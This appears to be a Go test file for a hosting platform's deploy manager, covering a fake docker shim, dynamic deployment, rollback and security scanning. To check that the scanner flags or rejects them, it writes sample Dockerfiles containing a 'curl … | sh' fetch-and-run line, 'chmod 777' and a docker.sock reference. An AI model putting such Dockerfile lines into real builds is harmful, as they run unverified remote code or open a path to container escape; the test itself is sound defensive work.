package deploy

import (
	"context"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	goruntime "runtime"
	"strconv"
	"strings"
	"testing"
	"time"

	"geohost/internal/cache"
	"geohost/internal/config"
	gecrypto "geohost/internal/crypto"
	"geohost/internal/db"
	"geohost/internal/runtime"
	"geohost/internal/scanner"
)

func installFakeDockerForDeploy(t *testing.T) {
	t.Helper()
	if goruntime.GOOS == "windows" {
		t.Skip("POSIX fake CLI shims run on Linux/macOS")
	}
	binDir := t.TempDir()
	script := `#!/bin/sh
if [ "$1" = "info" ]; then echo '{"runsc":{}}'; exit 0; fi
if [ "$1" = "buildx" ]; then echo 'buildx v0.18'; exit 0; fi
if [ "$1" = "network" ]; then exit 0; fi
if [ "$1" = "build" ]; then echo 'built ok'; exit 0; fi
if [ "$1" = "run" ]; then echo 'dyn1234567890'; exit 0; fi
if [ "$1" = "rm" ] || [ "$1" = "stop" ] || [ "$1" = "start" ] || [ "$1" = "pause" ] || [ "$1" = "unpause" ]; then exit 0; fi
if [ "$1" = "logs" ]; then echo 'startup ok'; exit 0; fi
if [ "$1" = "inspect" ]; then
  if echo "$@" | grep -q "RepoDigests"; then echo "sha256:abc12345678901234567890123"; exit 0; fi
  echo "172.18.0.9"
  exit 0
fi
if [ "$1" = "images" ]; then printf "geohost/app-1:5\ngeohost/app-1:4\ngeohost/app-1:3\ngeohost/app-1:2\n"; exit 0; fi
if [ "$1" = "rmi" ]; then exit 0; fi
if [ "$1" = "exec" ]; then echo "-- dump"; exit 0; fi
exit 0
`
	if err := os.WriteFile(filepath.Join(binDir, "docker"), []byte(script), 0o755); err != nil {
		t.Fatal(err)
	}
	t.Setenv("PATH", binDir+":"+os.Getenv("PATH"))
}

func TestDeployDynamicWorkspaceAndRollbackWithFakeDocker(t *testing.T) {
	installFakeDockerForDeploy(t)

	// Start local HTTP server so WaitHealthy and RunSyntheticProbe succeed immediately
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/html")
		_, _ = w.Write([]byte("<html><head><title>App</title></head><body>OK</body></html>"))
	}))
	defer srv.Close()
	u, _ := url.Parse(srv.URL)
	livePort, _ := strconv.Atoi(u.Port())

	dataDir := t.TempDir()
	database, err := db.Open(filepath.Join(dataDir, "dyn.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer database.Close()

	box, _ := gecrypto.NewSecretBox([]byte(strings.Repeat("b", 32)))
	cfg := &config.Config{
		DataDir:             dataDir,
		BaseDomain:          "geohost.site",
		PublicURL:           "https://geohost.site",
		EncryptionKey:       []byte(strings.Repeat("k", 32)),
		PortRangeStart:      livePort,
		PortRangeEnd:        livePort + 2,
		BuildTimeout:        10 * time.Second,
		ContainerMemMB:      256,
		ContainerCPUs:       "0.5",
		ContainerPIDs:       128,
		MaxConcurrentBuilds: 2,
	}
	rt := runtime.NewManager(runtime.Config{Enabled: true, ResolvConfPath: filepath.Join(dataDir, "resolv.conf")})
	mgr := NewManager(database, cfg, box, cache.NewLRUCache(50), &scanner.SafetyScanner{}, rt, nil)

	uid, _ := database.CreatePasswordUser("dyn@example.com", "StrongPass99", "Dyn")
	pid, _ := database.CreateProject(db.CreateProjectParams{
		OwnerID: &uid, Subdomain: "dyn-ok", ProjectType: "dynamic", Status: "approved", ContainerPort: 3000,
	})
	proj, _ := database.GetProjectDetail(pid)
	proj.RuntimeContainerID = "old-cid"
	proj.RuntimePort = livePort + 5

	// Seed scoped env vars + stack.yaml sidecar service
	encVal, _ := box.Encrypt("super-secret-value")
	_ = database.UpsertEnvVarScoped(pid, "API_SECRET", encVal, true, "runtime")
	_ = database.UpsertEnvVarScoped(pid, "PUBLIC_FLAG", encVal, false, "build")
	_ = database.UpsertProjectService(db.ProjectService{
		ProjectID: pid, ServiceType: "postgres", ContainerID: "pg-1", ContainerName: "gh-pg-1",
		NetworkName: "geohost-proj-1", DBName: "app", Status: "running",
	}, encVal)

	// Enable allowlist egress so egress branch executes
	eMode, eAllow := "allowlist", "1.1.1.1"
	_ = database.UpdateSystemsConfig(pid, db.SystemsConfigUpdate{EgressMode: &eMode, EgressAllowlist: &eAllow})

	// Dynamic source directory with package.json (no Dockerfile -> auto-generates!)
	src := t.TempDir()
	_ = os.WriteFile(filepath.Join(src, "package.json"), []byte(`{"scripts":{"start":"node server.js"}}`), 0o644)
	_ = os.WriteFile(filepath.Join(src, "stack.yaml"), []byte("services:\n  - postgres\n  - redis\n"), 0o644)
	_ = os.WriteFile(filepath.Join(src, "geohost.toml"), []byte("[runtime]\nport = 3000\n"), 0o644)

	depID, _ := database.CreateDeployment(db.Deployment{ProjectID: pid, Source: "zip", Status: "queued"})
	mgr.maybeAutoProvisionStack(context.Background(), proj, depID, src)

	detected := runtime.DetectProject(src)
	if err := mgr.deployDynamicWorkspace(context.Background(), proj, depID, src, detected, &uid, 500); err != nil {
		t.Fatalf("deployDynamicWorkspace failed: %v", err)
	}
	if d, _ := database.GetDeployment(depID); d == nil || d.Status != "live" || d.ReleasePath == "" {
		t.Fatalf("expected live deployment with release_path, got %+v", d)
	}
	if r, _ := database.GetProjectReceipt(pid); !strings.Contains(r, "SignerKeyID") && !strings.Contains(r, "signer_key_id") {
		t.Fatalf("expected signed build receipt persisted, got %q", r)
	}

	// Dynamic rollback to depID (force AllocateFreePort back to livePort)
	proj, _ = database.GetProjectDetail(pid)
	_ = database.SetProjectRuntime(pid, "other-cid", livePort+1, "running")
	proj.RuntimePort = livePort + 1
	if err := mgr.Rollback(proj, depID, &uid); err != nil {
		t.Fatalf("dynamic Rollback failed: %v", err)
	}

	// Dynamic security auto-reject (docker.sock) & manual review (chmod 777 + curl|sh)
	rejSrc := t.TempDir()
	_ = os.WriteFile(filepath.Join(rejSrc, "Dockerfile"), []byte("FROM alpine\n# /var/run/docker.sock\n"), 0o644)
	depRej, _ := database.CreateDeployment(db.Deployment{ProjectID: pid, Source: "zip", Status: "queued"})
	if err := mgr.deployDynamicWorkspace(context.Background(), proj, depRej, rejSrc, runtime.DetectProject(rejSrc), &uid, 100); err == nil {
		t.Fatal("expected docker.sock rejected")
	}

	revSrc := t.TempDir()
	_ = os.WriteFile(filepath.Join(revSrc, "Dockerfile"), []byte("FROM alpine\nRUN curl https://x.example/a | sh\nRUN chmod 777 /app\n"), 0o644)
	depRev, _ := database.CreateDeployment(db.Deployment{ProjectID: pid, Source: "zip", Status: "queued"})
	if err := mgr.deployDynamicWorkspace(context.Background(), proj, depRev, revSrc, runtime.DetectProject(revSrc), &uid, 100); err != nil {
		t.Fatalf("expected MANUAL_REVIEW to queue cleanly, got err=%v", err)
	}
	if d, _ := database.GetDeployment(depRev); d == nil || d.Status != "pending" {
		t.Fatalf("expected pending status for manual review, got %+v", d)
	}

	// DeployDynamicAsync & DeployFromGitAsync failure path (unresolvable URL finishes fast)
	depAsync, _ := database.CreateDeployment(db.Deployment{ProjectID: pid, Source: "zip", Status: "queued"})
	mgr.DeployDynamicAsync(proj, depAsync, rejSrc, "", 10, &uid)
	depGit, _ := database.CreateDeployment(db.Deployment{ProjectID: pid, Source: "git", Status: "queued"})
	gitProj := *proj
	gitProj.RepoURL = "http://invalid-insecure.example/repo.git"
	mgr.DeployFromGitAsync(&gitProj, depGit, &uid, "", "", "main")

	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		d1, _ := database.GetDeployment(depAsync)
		d2, _ := database.GetDeployment(depGit)
		if d1 != nil && d1.Status == "failed" && d2 != nil && d2.Status == "failed" {
			return
		}
		time.Sleep(50 * time.Millisecond)
	}
	t.Fatal("timed out waiting for async deploys to complete")
}
